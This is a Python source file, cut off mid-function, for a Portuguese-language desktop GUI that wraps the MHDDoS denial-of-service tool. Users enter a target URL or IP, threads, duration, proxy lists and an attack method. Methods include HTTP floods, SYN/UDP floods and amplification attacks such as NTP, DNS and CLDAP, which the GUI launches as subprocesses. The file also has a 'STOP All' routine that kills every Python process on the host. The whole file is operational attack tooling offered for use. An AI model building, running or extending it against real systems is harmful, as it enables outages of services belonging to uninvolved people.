import sys
import subprocess
import threading
import queue
from pathlib import Path
import json
import os

import customtkinter as ctk
from tkinter import filedialog, messagebox as mb
import tkinter as tk
import time as _time

# Imports para Tools
from icmplib import ping
from psutil import cpu_percent, net_io_counters, process_iter, virtual_memory
from requests import get
from dns import resolver
from contextlib import suppress

# Evitar executar lógica do start.py, apenas importar a definição de métodos
from start import Methods, ToolsConsole


class MHDDoSGUI(ctk.CTk):
    def __init__(self):
        super().__init__()
        self.title("MHDDoS - GUI | Developed by @dzk")
        self.geometry("980x680")

        ctk.set_appearance_mode("Dark")
        ctk.set_default_color_theme("dark-blue")

        # Estado de execução
        self.process: subprocess.Popen | None = None
        self.reader_thread: threading.Thread | None = None
        self.output_queue: queue.Queue[tuple[str, str]] = queue.Queue()
        self.stop_reader = threading.Event()
        self.log_file_path = Path(os.path.expanduser("~")) / ".mhddos_gui.log"
        self.captured_lines: list[str] = []

        # Métodos
        self.layer7_methods = sorted(list(Methods.LAYER7_METHODS))
        self.layer4_methods = sorted(list(Methods.LAYER4_METHODS))
        self.all_methods = sorted(list(Methods.ALL_METHODS))

        # Config persistente
        self.config_path = Path(os.path.expanduser("~")) / ".mhddos_gui.json"
        self.last_config: dict = {}

        # Layout principal: formulário à esquerda, logs à direita/embaixo
        self.grid_columnconfigure(0, weight=1)
        self.grid_columnconfigure(1, weight=2)
        self.grid_rowconfigure(1, weight=1)

        self._build_form()
        self._build_output()
        self._build_statusbar()
        self._bind_events()
        self._toggle_fields()
        self._load_config()
        self.after(500, self._poll_process)

    def _build_form(self):
        form = ctk.CTkFrame(self)
        form.grid(row=0, column=0, rowspan=1, sticky="nsew", padx=10, pady=(10, 5))
        form.grid_columnconfigure(0, weight=1)
        form.grid_rowconfigure(0, weight=1)

        # Top bar: tema e escala
        topbar = ctk.CTkFrame(self)
        topbar.grid(row=1, column=0, sticky="ew", padx=10, pady=(0, 5))
        topbar.grid_columnconfigure(0, weight=1)
        ctk.CTkLabel(topbar, text="Tema:").grid(row=0, column=0, padx=(8, 4), pady=4, sticky="e")
        self.theme_cb = ctk.CTkComboBox(topbar, values=["Dark", "Light", "System"], state="readonly", width=120)
        self.theme_cb.set("Dark")
        self.theme_cb.grid(row=0, column=1, padx=(0, 10), pady=4, sticky="w")
        ctk.CTkLabel(topbar, text="Escala:").grid(row=0, column=2, padx=(8, 4), pady=4, sticky="e")
        self.scale_cb = ctk.CTkComboBox(topbar, values=["80%", "90%", "100%", "110%", "120%"], state="readonly", width=120)
        self.scale_cb.set("100%")
        self.scale_cb.grid(row=0, column=3, padx=(0, 10), pady=4, sticky="w")
        ctk.CTkLabel(topbar, text="Developed by @dzk", text_color="#39ff14").grid(row=0, column=4, padx=(20, 10), pady=4, sticky="e")
        ctk.CTkLabel(topbar, text="Métodos Populares:").grid(row=0, column=5, padx=(10, 4), pady=4, sticky="e")
        popular_methods = ["GET (L7)", "POST (L7)", "CFB (L7)", "TCP (L4)", "UDP (L4)", "SYN (L4)", "Personalizado"]
        self.popular_cb = ctk.CTkComboBox(topbar, values=popular_methods, state="readonly", width=150)
        self.popular_cb.set("Personalizado")
        self.popular_cb.grid(row=0, column=6, padx=(0, 8), pady=4, sticky="w")
        self.popular_cb.bind("<<ComboboxSelected>>", lambda e: self._load_popular())
        ctk.CTkButton(topbar, text="Documentação", width=140, command=self._show_docs).grid(row=0, column=7, padx=(10, 8), pady=4, sticky="e")

        # Tabs L7/L4/Tools
        self.tabs = ctk.CTkTabview(form)
        self.tabs.grid(row=0, column=0, sticky="nsew", padx=8, pady=8)
        tab_l7 = self.tabs.add("Layer 7")
        tab_l4 = self.tabs.add("Layer 4")
        tab_tools = self.tabs.add("Tools")

        for t in (tab_l7, tab_l4, tab_tools):
            for i in range(8):
                t.grid_rowconfigure(i, weight=0)
            t.grid_columnconfigure(1, weight=1)

        # Comuns
        ctk.CTkLabel(tab_l7, text="Método").grid(row=0, column=0, sticky="w", padx=8, pady=(10, 4))
        self.method_l7_cb = ctk.CTkComboBox(tab_l7, values=self.layer7_methods, state="readonly")
        # Selecionar GET como padrão se disponível
        if "GET" in self.layer7_methods:
            self.method_l7_cb.set("GET")
        elif self.layer7_methods:
            self.method_l7_cb.set(self.layer7_methods[0])
        self.method_l7_cb.grid(row=0, column=1, sticky="ew", padx=8, pady=(10, 4))

        ctk.CTkLabel(tab_l4, text="Método").grid(row=0, column=0, sticky="w", padx=8, pady=(10, 4))
        self.method_l4_cb = ctk.CTkComboBox(tab_l4, values=self.layer4_methods, state="readonly")
        # Selecionar TCP como padrão se disponível
        if "TCP" in self.layer4_methods:
            self.method_l4_cb.set("TCP")
        elif self.layer4_methods:
            self.method_l4_cb.set(self.layer4_methods[0])
        self.method_l4_cb.grid(row=0, column=1, sticky="ew", padx=8, pady=(10, 4))

        # Alvo, Threads, Duração (compartilhados na UI abaixo das tabs)
        shared = ctk.CTkFrame(self)
        shared.grid(row=2, column=0, sticky="nsew", padx=10, pady=(0, 10))
        for i in range(1):
            shared.grid_columnconfigure(i, weight=1)

        grid = ctk.CTkFrame(shared)
        grid.grid(row=0, column=0, sticky="nsew")
        for i in range(3):
            grid.grid_columnconfigure(i * 2 + 1, weight=1)

        ctk.CTkLabel(grid, text="Alvo (URL ou IP:PORT)").grid(row=0, column=0, sticky="w", padx=8, pady=4)
        self.target_entry = ctk.CTkEntry(grid)
        self.target_entry.grid(row=0, column=1, sticky="ew", padx=8, pady=4)

        ctk.CTkLabel(grid, text="Threads").grid(row=0, column=2, sticky="w", padx=8, pady=4)
        self.threads_entry = ctk.CTkEntry(grid)
        self.threads_entry.insert(0, "250")
        self.threads_entry.grid(row=0, column=3, sticky="ew", padx=8, pady=4)

        ctk.CTkLabel(grid, text="Duração (s)").grid(row=0, column=4, sticky="w", padx=8, pady=4)
        self.duration_entry = ctk.CTkEntry(grid)
        self.duration_entry.insert(0, "60")
        self.duration_entry.grid(row=0, column=5, sticky="ew", padx=8, pady=4)

        # Específicos L7
        ctk.CTkLabel(tab_l7, text="Socks Type (0/1/4/5/6)").grid(row=1, column=0, sticky="w", padx=8, pady=4)
        self.socks_entry = ctk.CTkEntry(tab_l7)
        self.socks_entry.insert(0, "0")
        self.socks_entry.grid(row=1, column=1, sticky="ew", padx=8, pady=4)

        ctk.CTkLabel(tab_l7, text="Proxy file (em files/proxies)").grid(row=2, column=0, sticky="w", padx=8, pady=4)
        proxy_row = ctk.CTkFrame(tab_l7)
        proxy_row.grid(row=2, column=1, sticky="ew", padx=8, pady=4)
        proxy_row.grid_columnconfigure(0, weight=1)
        self.proxy_entry = ctk.CTkEntry(proxy_row)
        self.proxy_entry.insert(0, "http.txt")
        self.proxy_entry.grid(row=0, column=0, sticky="ew", padx=(0, 6))
        ctk.CTkButton(proxy_row, text="Selecionar", width=100, command=self._choose_proxy).grid(row=0, column=1)

        ctk.CTkLabel(tab_l7, text="RPC (L7)").grid(row=3, column=0, sticky="w", padx=8, pady=4)
        self.rpc_entry = ctk.CTkEntry(tab_l7)
        self.rpc_entry.insert(0, "100")
        self.rpc_entry.grid(row=3, column=1, sticky="ew", padx=8, pady=4)
        
        # Preencher campos L7 com valores padrão
        self._set_defaults_l7()

        # Específicos L4: uso de proxy opcional
        ctk.CTkLabel(tab_l4, text="Socks Type (0/1/4/5/6)").grid(row=1, column=0, sticky="w", padx=8, pady=4)
        self.socks_l4_entry = ctk.CTkEntry(tab_l4)
        self.socks_l4_entry.insert(0, "")
        self.socks_l4_entry.grid(row=1, column=1, sticky="ew", padx=8, pady=4)

        ctk.CTkLabel(tab_l4, text="Proxy file (em files/proxies)").grid(row=2, column=0, sticky="w", padx=8, pady=4)
        proxy_row_l4 = ctk.CTkFrame(tab_l4)
        proxy_row_l4.grid(row=2, column=1, sticky="ew", padx=8, pady=4)
        proxy_row_l4.grid_columnconfigure(0, weight=1)
        self.proxy_l4_entry = ctk.CTkEntry(proxy_row_l4)
        self.proxy_l4_entry.insert(0, "")
        self.proxy_l4_entry.grid(row=0, column=0, sticky="ew", padx=(0, 6))
        ctk.CTkButton(proxy_row_l4, text="Selecionar", width=100, command=self._choose_proxy_l4).grid(row=0, column=1)
        
        # Preencher campos L4 com valores padrão
        self._set_defaults_l4()
        
        # Aba Tools
        self._build_tools_tab(tab_tools)

        # Botões
        btns = ctk.CTkFrame(self)
        btns.grid(row=3, column=0, sticky="ew", padx=10, pady=(0, 10))
        btns.grid_columnconfigure(0, weight=1)
        btns.grid_columnconfigure(1, weight=1)
        btns.grid_columnconfigure(2, weight=1)
        self.start_btn = ctk.CTkButton(btns, text="Iniciar", command=self.start_attack)
        self.stop_btn = ctk.CTkButton(btns, text="Parar", command=self.stop_attack, state="disabled")
        self.stop_all_btn = ctk.CTkButton(btns, text="STOP All", command=self.stop_all_attacks, fg_color="#8b0000", hover_color="#a00000")
        self.start_btn.grid(row=0, column=0, padx=6, pady=6, sticky="ew")
        self.stop_btn.grid(row=0, column=1, padx=6, pady=6, sticky="ew")
        self.stop_all_btn.grid(row=0, column=2, padx=6, pady=6, sticky="ew")

    def _build_output(self):
        out_frame = ctk.CTkFrame(self)
        out_frame.grid(row=0, column=1, rowspan=4, sticky="nsew", padx=(0, 10), pady=10)
        out_frame.grid_rowconfigure(0, weight=1)
        out_frame.grid_columnconfigure(0, weight=1)

        # Text + Scrollbar com suporte a cores via tags
        self.output = tk.Text(out_frame, wrap="word", height=10, undo=False)
        self.output.grid(row=0, column=0, sticky="nsew", padx=(8, 0), pady=8)
        self.scroll = ctk.CTkScrollbar(out_frame, command=self.output.yview)
        self.scroll.grid(row=0, column=1, sticky="ns", padx=(0, 8), pady=8)
        # Visual hacking: terminal verde em fundo escuro e fonte monoespaçada
        self.output.configure(yscrollcommand=self.scroll.set, state="normal", bg="#0b0f0a", fg="#39ff14", insertbackground="#39ff14", font=("Consolas", 11))
        # Tags de cores
        self.output.tag_config("INFO", foreground="#00e5ff")
        self.output.tag_config("WARN", foreground="#ffd166")
        self.output.tag_config("ERROR", foreground="#ff6b6b")
        self.output.tag_config("STDOUT", foreground="#a8f0a1")
        # Opção de pop-ups
        opts = ctk.CTkFrame(out_frame)
        opts.grid(row=1, column=0, sticky="ew", padx=8, pady=(0,8))
        opts.grid_columnconfigure(0, weight=1)
        self.popup_var = ctk.BooleanVar(value=True)
        self.popup_chk = ctk.CTkCheckBox(opts, text="Notificar com pop-ups", variable=self.popup_var)
        self.popup_chk.grid(row=0, column=0, sticky="w")
        ctk.CTkButton(opts, text="Salvar .txt", width=120, command=self._save_logs).grid(row=0, column=1, padx=6)

    def _build_statusbar(self):
        status = ctk.CTkFrame(self)
        status.grid(row=4, column=0, columnspan=2, sticky="ew", padx=10, pady=(0, 10))
        status.grid_columnconfigure(0, weight=1)
        self.status_label = ctk.CTkLabel(status, text="Pronto")
        self.status_label.grid(row=0, column=0, sticky="w", padx=8, pady=4)
        self.progress = ctk.CTkProgressBar(status, progress_color="#2ecc71")
        self.progress.set(0)
        self.progress.grid(row=0, column=1, sticky="ew", padx=8, pady=4)

    def _bind_events(self):
        # Métodos com detecção de mudança manual
        def method_l7_changed(e):
            self._toggle_fields()
            self._on_field_edited()
        def method_l4_changed(e):
            self._toggle_fields()
            self._on_field_edited()
        
        self.method_l7_cb.bind("<<ComboboxSelected>>", method_l7_changed)
        self.method_l4_cb.bind("<<ComboboxSelected>>", method_l4_changed)
        self.theme_cb.bind("<<ComboboxSelected>>", self._on_theme_change)
        self.scale_cb.bind("<<ComboboxSelected>>", self._on_scale_change)
        # Detectar edições manuais para mudar para "Personalizado"
        self._bind_field_changes()
        self.after(150, self._drain_output)
    
    def _bind_field_changes(self):
        """Bind eventos de mudança nos campos para atualizar o combobox de métodos populares"""
        # Campos de entrada (Entry) - detectar edições de texto
        text_fields = [
            self.target_entry,
            self.threads_entry,
            self.duration_entry,
            self.socks_entry,
            self.proxy_entry,
            self.rpc_entry,
            self.socks_l4_entry,
            self.proxy_l4_entry,
        ]
        for field in text_fields:
            field.bind("<KeyRelease>", lambda e: self._on_field_edited())
    
    def _on_field_edited(self, event=None):
        """Chamado quando qualquer campo é editado manualmente"""
        # Só mudar para Personalizado se não estiver sendo carregado por um método popular
        if hasattr(self, '_loading_popular') and self._loading_popular:
            return
        current = self.popular_cb.get()
        if current != "Personalizado":
            # Pequeno delay para evitar mudanças durante o carregamento
            def update_if_needed():
                if self.popular_cb.get() != "Personalizado":
                    self.popular_cb.set("Personalizado")
            self.after(150, update_if_needed)

    def _toggle_fields(self):
        active = self.tabs.get()
        method = (self.method_l7_cb.get() if active == "Layer 7" else self.method_l4_cb.get()).upper()
        is_l7 = method in self.layer7_methods
        if hasattr(self, "rpc_entry"):
            self.rpc_entry.configure(state="normal" if is_l7 else "disabled")

    def _set_defaults_l7(self):
        """Preenche campos L7 com valores padrão razoáveis"""
        if not self.method_l7_cb.get():
            self.method_l7_cb.set("GET")
        if not self.target_entry.get():
            # Não preencher alvo, usuário deve informar
            pass
        if not self.threads_entry.get() or self.threads_entry.get() == "250":
            pass  # Já tem padrão
        if not self.duration_entry.get() or self.duration_entry.get() == "60":
            pass  # Já tem padrão
        if not self.socks_entry.get() or self.socks_entry.get() == "0":
            pass  # Já tem padrão
        if not self.proxy_entry.get() or self.proxy_entry.get() == "http.txt":
            pass  # Já tem padrão
        if not self.rpc_entry.get() or self.rpc_entry.get() == "100":
            pass  # Já tem padrão

    def _set_defaults_l4(self):
        """Preenche campos L4 com valores padrão razoáveis"""
        if not self.method_l4_cb.get():
            self.method_l4_cb.set("TCP")
        if not self.target_entry.get():
            # Não preencher alvo, usuário deve informar
            pass
        if not self.threads_entry.get() or self.threads_entry.get() == "250":
            pass  # Já tem padrão
        if not self.duration_entry.get() or self.duration_entry.get() == "60":
            pass  # Já tem padrão

    def _build_tools_tab(self, tab):
        """Constrói a aba Tools com todas as ferramentas disponíveis"""
        row = 0
        
        # INFO - Informações de IP/Domínio
        ctk.CTkLabel(tab, text="INFO - Informações de IP/Domínio").grid(row=row, column=0, sticky="w", padx=8, pady=(10, 4))
        info_frame = ctk.CTkFrame(tab)
        info_frame.grid(row=row, column=1, sticky="ew", padx=8, pady=(10, 4))
        info_frame.grid_columnconfigure(0, weight=1)
        self.info_entry = ctk.CTkEntry(info_frame, placeholder_text="exemplo.com ou IP")
        self.info_entry.grid(row=0, column=0, sticky="ew", padx=(0, 6))
        ctk.CTkButton(info_frame, text="Executar", width=100, command=self._run_info).grid(row=0, column=1)
        row += 1
        
        # PING - Ping de servidor
        ctk.CTkLabel(tab, text="PING - Ping de servidor").grid(row=row, column=0, sticky="w", padx=8, pady=4)
        ping_frame = ctk.CTkFrame(tab)
        ping_frame.grid(row=row, column=1, sticky="ew", padx=8, pady=4)
        ping_frame.grid_columnconfigure(0, weight=1)
        self.ping_entry = ctk.CTkEntry(ping_frame, placeholder_text="exemplo.com ou IP")
        self.ping_entry.grid(row=0, column=0, sticky="ew", padx=(0, 6))
        ctk.CTkButton(ping_frame, text="Executar", width=100, command=self._run_ping).grid(row=0, column=1)
        row += 1
        
        # CHECK - Verificar status de website
        ctk.CTkLabel(tab, text="CHECK - Status de website").grid(row=row, column=0, sticky="w", padx=8, pady=4)
        check_frame = ctk.CTkFrame(tab)
        check_frame.grid(row=row, column=1, sticky="ew", padx=8, pady=4)
        check_frame.grid_columnconfigure(0, weight=1)
        self.check_entry = ctk.CTkEntry(check_frame, placeholder_text="https://exemplo.com")
        self.check_entry.grid(row=0, column=0, sticky="ew", padx=(0, 6))
        ctk.CTkButton(check_frame, text="Executar", width=100, command=self._run_check).grid(row=0, column=1)
        row += 1
        
        # TSSRV - TeamSpeak SRV Resolver
        ctk.CTkLabel(tab, text="TSSRV - TeamSpeak SRV").grid(row=row, column=0, sticky="w", padx=8, pady=4)
        tssrv_frame = ctk.CTkFrame(tab)
        tssrv_frame.grid(row=row, column=1, sticky="ew", padx=8, pady=4)
        tssrv_frame.grid_columnconfigure(0, weight=1)
        self.tssrv_entry = ctk.CTkEntry(tssrv_frame, placeholder_text="dominio.com")
        self.tssrv_entry.grid(row=0, column=0, sticky="ew", padx=(0, 6))
        ctk.CTkButton(tssrv_frame, text="Executar", width=100, command=self._run_tssrv).grid(row=0, column=1)
        row += 1
        
        # DSTAT - Estatísticas de rede
        ctk.CTkLabel(tab, text="DSTAT - Estatísticas em tempo real").grid(row=row, column=0, sticky="w", padx=8, pady=4)
        dstat_frame = ctk.CTkFrame(tab)
        dstat_frame.grid(row=row, column=1, sticky="ew", padx=8, pady=4)
        self.dstat_running = False
        self.dstat_btn = ctk.CTkButton(dstat_frame, text="Iniciar DSTAT", width=150, command=self._toggle_dstat)
        self.dstat_btn.grid(row=0, column=0, padx=6)
        row += 1
        
        # CFIP, DNS - Em desenvolvimento
        ctk.CTkLabel(tab, text="CFIP, DNS - Em breve").grid(row=row, column=0, columnspan=2, sticky="w", padx=8, pady=(10, 4))

    def _load_popular(self):
        """Carrega configurações de métodos populares e seta todos os campos automaticamente"""
        selected = self.popular_cb.get()
        if selected == "Personalizado":
            # Ao selecionar Personalizado, manter os valores atuais dos campos
            return
        
        # Flag para evitar que edições durante o carregamento mudem para Personalizado
        self._loading_popular = True
        
        try:
            method_name = selected.split()[0]
            is_l7 = "(L7)" in selected
            
            if is_l7:
                # Mudar para aba Layer 7
                self.tabs.set("Layer 7")
                if method_name in self.layer7_methods:
                    self.method_l7_cb.set(method_name)
                    
                    # Configurações padrão para L7
                    self.socks_entry.delete(0, "end")
                    self.socks_entry.insert(0, "0")
                    self.proxy_entry.delete(0, "end")
                    self.proxy_entry.insert(0, "http.txt")
                    self.rpc_entry.delete(0, "end")
                    self.rpc_entry.insert(0, "100")
                    
                    # Manter threads e duração se já tiver valores, senão usar padrão
                    if not self.threads_entry.get() or self.threads_entry.get() == "":
                        self.threads_entry.delete(0, "end")
                        self.threads_entry.insert(0, "250")
                    if not self.duration_entry.get() or self.duration_entry.get() == "":
                        self.duration_entry.delete(0, "end")
                        self.duration_entry.insert(0, "60")
            else:
                # Mudar para aba Layer 4
                self.tabs.set("Layer 4")
                if method_name in self.layer4_methods:
                    self.method_l4_cb.set(method_name)
                    
                    # L4 sem proxy por padrão (campos vazios)
                    self.socks_l4_entry.delete(0, "end")
                    self.proxy_l4_entry.delete(0, "end")
                    
                    # Manter threads e duração se já tiver valores, senão usar padrão
                    if not self.threads_entry.get() or self.threads_entry.get() == "":
                        self.threads_entry.delete(0, "end")
                        self.threads_entry.insert(0, "250")
                    if not self.duration_entry.get() or self.duration_entry.get() == "":
                        self.duration_entry.delete(0, "end")
                        self.duration_entry.insert(0, "60")
            
            self.log("INFO", f"Configuração '{selected}' carregada. Campos configurados automaticamente.")
        finally:
            # Remover flag após um pequeno delay para permitir que os binds sejam processados
            self.after(200, lambda: setattr(self, '_loading_popular', False))

    def append_output(self, text: str, tag: str = "STDOUT"):
        try:
            self.output.insert("end", text, tag)
            self.output.see("end")
        except Exception:
            pass
        # persistir logs
        try:
            with self.log_file_path.open("a", encoding="utf-8") as f:
                f.write(text)
        except Exception:
            pass
        # manter em memória
        try:
            self.captured_lines.append(text)
        except Exception:
            pass

    def log(self, level: str, message: str, popup: bool = False):
        prefix = level.upper()
        self.append_output(f"[{prefix}] {message}\n", tag=prefix if prefix in {"INFO","WARN","ERROR"} else "STDOUT")
        try:
            print(f"[{prefix}] {message}")
        except Exception:
            pass
        if popup and self.popup_var.get():
            try:
                if prefix == "ERROR":
                    mb.showerror("MHDDoS", message, parent=self)
                elif prefix == "WARN":
                    mb.showwarning("MHDDoS", message, parent=self)
                else:
                    mb.showinfo("MHDDoS", message, parent=self)
            except Exception:
                # ambiente sem display ou não-interativo
                pass

    def _reader(self, proc: subprocess.Popen):
        while not self.stop_reader.is_set():
            line = proc.stdout.readline()
            if not line:
                break
            try:
                text = line.decode(errors="ignore")
                if "Attack Started to" in text:
                    continue
                self.output_queue.put((text, "STDOUT"))
            except Exception:
                self.output_queue.put((line, "STDOUT"))

    def _drain_output(self):
        try:
            while True:
                item = self.output_queue.get_nowait()
                if isinstance(item, tuple) and len(item) == 2:
                    line, tag = item
                    self.append_output(line, tag=tag)
                else:
                    self.append_output(str(item))
        except queue.Empty:
            pass
        finally:
            self.after(150, self._drain_output)

    def _save_logs(self):
        try:
            path = filedialog.asksaveasfilename(title="Salvar logs em .txt", defaultextension=".txt",
                                                filetypes=[("Texto", "*.txt"), ("Todos", "*.*")])
            if not path:
                return
            content = ''.join(self.captured_lines)
            Path(path).write_text(content, encoding="utf-8")
            self.log("INFO", f"Logs salvos em: {path}")
        except Exception as e:
            self.log("ERROR", f"Falha ao salvar logs: {e}", popup=True)

    def _build_command(self) -> list[str] | None:
        active = self.tabs.get()
        method = ((self.method_l7_cb.get() if active == "Layer 7" else self.method_l4_cb.get()) or "").upper().strip()
        target = (self.target_entry.get() or "").strip()
        threads = (self.threads_entry.get() or "").strip()
        duration = (self.duration_entry.get() or "").strip()
        socks = (self.socks_entry.get() or "0").strip() if active == "Layer 7" else (self.socks_l4_entry.get() or "").strip()
        proxy = (self.proxy_entry.get() or "http.txt").strip() if active == "Layer 7" else (self.proxy_l4_entry.get() or "").strip()
        rpc = (self.rpc_entry.get() or "100").strip() if active == "Layer 7" else ""

        if not method or not target or not threads or not duration:
            self.log("ERROR", "Preencha método, alvo, threads e duração.", popup=True)
            return None

        script = str(Path("start.py").absolute())

        if method in self.layer7_methods:
            # L7: python3 start.py <method> <url> <socks_type> <threads> <proxylist> <rpc> <duration>
            cmd = [sys.executable, script, method, target, socks, threads, proxy, rpc, duration]
            return self._ensure_unbuffered(cmd)

        # L4
        # L4 base: python3 start.py <method> <ip:port> <threads> <duration>
        # L4 proxied: python3 start.py <method> <ip:port> <threads> <duration> <socks_type> <proxylist>
        cmd = [sys.executable, script, method, target, threads, duration]
        if socks and proxy:
            cmd.extend([socks, proxy])
        return self._ensure_unbuffered(cmd)

    def _choose_proxy(self):
        path = filedialog.askopenfilename(title="Selecione lista de proxies",
                                          initialdir=str((Path.cwd() / "files/proxies").absolute()))
        if path:
            # salvar apenas o nome relativo se estiver dentro de files/proxies
            try:
                proxies_dir = (Path.cwd() / "files/proxies").resolve()
                rel = Path(path).resolve().relative_to(proxies_dir)
                self.proxy_entry.delete(0, "end")
                self.proxy_entry.insert(0, str(rel))
            except Exception:
                self.proxy_entry.delete(0, "end")
                self.proxy_entry.insert(0, str(Path(path).name))

    def _choose_proxy_l4(self):
        path = filedialog.askopenfilename(title="Selecione lista de proxies",
                                          initialdir=str((Path.cwd() / "files/proxies").absolute()))
        if path:
            try:
                proxies_dir = (Path.cwd() / "files/proxies").resolve()
                rel = Path(path).resolve().relative_to(proxies_dir)
                self.proxy_l4_entry.delete(0, "end")
                self.proxy_l4_entry.insert(0, str(rel))
            except Exception:
                self.proxy_l4_entry.delete(0, "end")
                self.proxy_l4_entry.insert(0, str(Path(path).name))

    def start_attack(self):
        if self.process and self.process.poll() is None:
            self.log("WARN", "Já está em execução.", popup=True)
            return

        # Validar Raw Socket antes de iniciar
        active = self.tabs.get()
        method = ((self.method_l7_cb.get() if active == "Layer 7" else self.method_l4_cb.get()) or "").upper().strip()
        
        # Métodos que requerem Raw Socket
        raw_socket_methods = {"NTP", "DNS", "RDP", "CHAR", "MEM", "CLDAP", "ARD", "SYN", "ICMP"}
        if method in raw_socket_methods:
            if not ToolsConsole.checkRawSocket():
                self.log("ERROR", f"O método {method} requer Raw Socket. No Linux, execute com sudo. No Windows, execute como Administrador.", popup=True)
                return

        cmd = self._build_command()
        if not cmd:
            return

        try:
            # Não abrir pop-up no início
            self.log("INFO", f"Executando: {' '.join(cmd)}", popup=False)
            self.stop_reader.clear()
            env = os.environ.copy()
            env["PYTHONUNBUFFERED"] = "1"
            self.process = subprocess.Popen(
                cmd,
                stdout=subprocess.PIPE,
                stderr=subprocess.STDOUT,
                bufsize=1,
                universal_newlines=True,
                text=True,
                env=env,
            )
            self.reader_thread = threading.Thread(target=self._reader, args=(self.process,), daemon=True)
            self.reader_thread.start()
            self.start_btn.configure(state="disabled", fg_color="#145a32", hover_color="#1e8449")
            self.stop_btn.configure(state="normal", fg_color="#7d1a1a", hover_color="#922b21")
            self.configure(cursor="watch")
            # Status e progress
            self.status_label.configure(text="Em execução")
            self._start_countdown()
        except FileNotFoundError:
            self.log("ERROR", "Python ou script não encontrado.", popup=True)
        except Exception as e:
            self.log("ERROR", f"Erro ao iniciar: {e}", popup=True)

    def stop_attack(self):
        if not self.process:
            return
        try:
            self.log("INFO", "Encerrando execução...")
            self.stop_reader.set()
            if self.process.poll() is None:
                self.process.terminate()
                try:
                    self.process.wait(timeout=5)
                except subprocess.TimeoutExpired:
                    self.process.kill()
        finally:
            self.start_btn.configure(state="normal")
            self.stop_btn.configure(state="disabled")
            self.process = None
            self.status_label.configure(text="Pronto")
            self.progress.set(0)
            self._save_config()
            self.configure(cursor="")

    def _start_countdown(self):
        # tenta ler a duração e fazer contagem regressiva visual
        try:
            total = int((self.duration_entry.get() or "0").strip())
        except Exception:
            total = 0
        if total <= 0:
            return
        end_ts = threading.Event()

        def updater():
            import time as _time
            start = _time.time()
            while self.process and self.process.poll() is None:
                elapsed = _time.time() - start
                frac = max(0.0, min(1.0, elapsed / total))
                try:
                    # cor dinâmica da barra
                    if frac < 0.5:
                        color = "#2ecc71"  # verde
                    elif frac < 0.85:
                        color = "#f1c40f"  # amarelo
                    else:
                        color = "#e74c3c"  # vermelho
                    self.progress.configure(progress_color=color)
                    self.progress.set(frac)
                    rem = max(0, int(total - elapsed))
                    self.status_label.configure(text=f"Restante: {rem}s")
                except Exception:
                    pass
                if frac >= 1.0:
                    break
                _time.sleep(0.3)
        threading.Thread(target=updater, daemon=True).start()

    def _ensure_unbuffered(self, base_cmd: list[str]) -> list[str]:
        try:
            exe = (base_cmd[0] or "").lower()
        except Exception:
            return base_cmd
        if exe.endswith("python") or exe.endswith("python.exe"):
            if len(base_cmd) < 2 or base_cmd[1] != "-u":
                return [base_cmd[0], "-u", *base_cmd[1:]]
        return base_cmd

    def _poll_process(self):
        # verifica término do processo para atualizar UI e notificar
        try:
            if self.process and self.process.poll() is not None:
                code = self.process.returncode
                self.log("INFO", f"Execução finalizada (código {code}).", popup=True)
                self.start_btn.configure(state="normal")
                self.stop_btn.configure(state="disabled")
                self.process = None
                self.status_label.configure(text="Pronto")
                self.progress.set(1)
                self.configure(cursor="")
        except Exception:
            pass
        finally:
            self.after(500, self._poll_process)

    def stop_all_attacks(self):
        """Para todos os ataques Python em execução (STOP global)"""
        try:
            stopped = 0
            for proc in process_iter():
                proc_name = proc.name().lower()
                if proc_name in ("python.exe", "python", "python3", "python3.exe"):
                    try:
                        proc.kill()
                        stopped += 1
                    except Exception:
                        pass
            if stopped > 0:
                self.log("INFO", f"Todos os ataques foram parados! ({stopped} processo(s) encerrado(s))", popup=True)
                if self.process:
                    self.stop_attack()
            else:
                self.log("INFO", "Nenhum processo de ataque encontrado em execução.")
        except Exception as e:
            self.log("ERROR", f"Erro ao parar todos os ataques: {e}", popup=True)

    def _run_info(self):
        """Executa INFO - Informações de IP/Domínio"""
        domain = self.info_entry.get().strip()
        if not domain:
            self.log("ERROR", "Digite um domínio ou IP", popup=True)
            return
        
        def run():
            try:
                domain_clean = domain.replace('https://', '').replace('http://', '')
                if "/" in domain_clean:
                    domain_clean = domain_clean.split("/")[0]
                
                self.log("INFO", f"Buscando informações de {domain_clean}...")
                info = ToolsConsole.info(domain_clean)
                
                if not info.get("success"):
                    self.log("ERROR", "Erro ao obter informações")
                    return
                
                result = (
                    f"Informações de {domain_clean}:\n"
                    f"País: {info.get('country', 'N/A')}\n"
                    f"Cidade: {info.get('city', 'N/A')}\n"
                    f"Organização: {info.get('org', 'N/A')}\n"
                    f"ISP: {info.get('isp', 'N/A')}\n"
                    f"Região: {info.get('region', 'N/A')}\n"
                )
                self.log("INFO", result)
            except Exception as e:
                self.log("ERROR", f"Erro ao executar INFO: {e}")
        
        threading.Thread(target=run, daemon=True).start()

    def _run_ping(self):
        """Executa PING"""
        domain = self.ping_entry.get().strip()
        if not domain:
            self.log("ERROR", "Digite um domínio ou IP", popup=True)
            return
        
        def run():
            try:
                domain_clean = domain.replace('https://', '').replace('http://', '')
                if "/" in domain_clean:
                    domain_clean = domain_clean.split("/")[0]
                
                self.log("INFO", f"Fazendo ping em {domain_clean}...")
                r = ping(domain_clean, count=5, interval=0.2)
                
                result = (
                    f"Ping para {domain_clean}:\n"
                    f"Endereço: {r.address}\n"
                    f"Ping médio: {r.avg_rtt}ms\n"
                    f"Pacotes aceitos: {r.packets_received}/{r.packets_sent}\n"
                    f"Status: {'ONLINE' if r.is_alive else 'OFFLINE'}\n"
                )
                self.log("INFO", result)
            except Exception as e:
                self.log("ERROR", f"Erro ao executar PING: {e}")
        
        threading.Thread(target=run, daemon=True).start()

    def _run_check(self):
        """Executa CHECK - Verificar status de website"""
        url = self.check_entry.get().strip()
        if not url:
            self.log("ERROR", "Digite uma URL", popup=True)
            return
        
        def run():
            try:
                if not url.startswith(("http://", "https://")):
                    url_full = "https://" + url
                else:
                    url_full = url
                
                self.log("INFO", f"Verificando status de {url_full}...")
                with get(url_full, timeout=20) as r:
                    status = "ONLINE" if r.status_code <= 500 else "OFFLINE"
                    result = f"Status de {url_full}:\nCódigo: {r.status_code}\nStatus: {status}\n"
                    self.log("INFO", result)
            except Exception as e:
                self.log("ERROR", f"Erro ao verificar website: {e}")
        
        threading.Thread(target=run, daemon=True).start()

    def _run_tssrv(self):
        """Executa TSSRV - TeamSpeak SRV Resolver"""
        domain = self.tssrv_entry.get().strip()
        if not domain:
            self.log("ERROR", "Digite um domínio", popup=True)
            return
        
        def run():
            try:
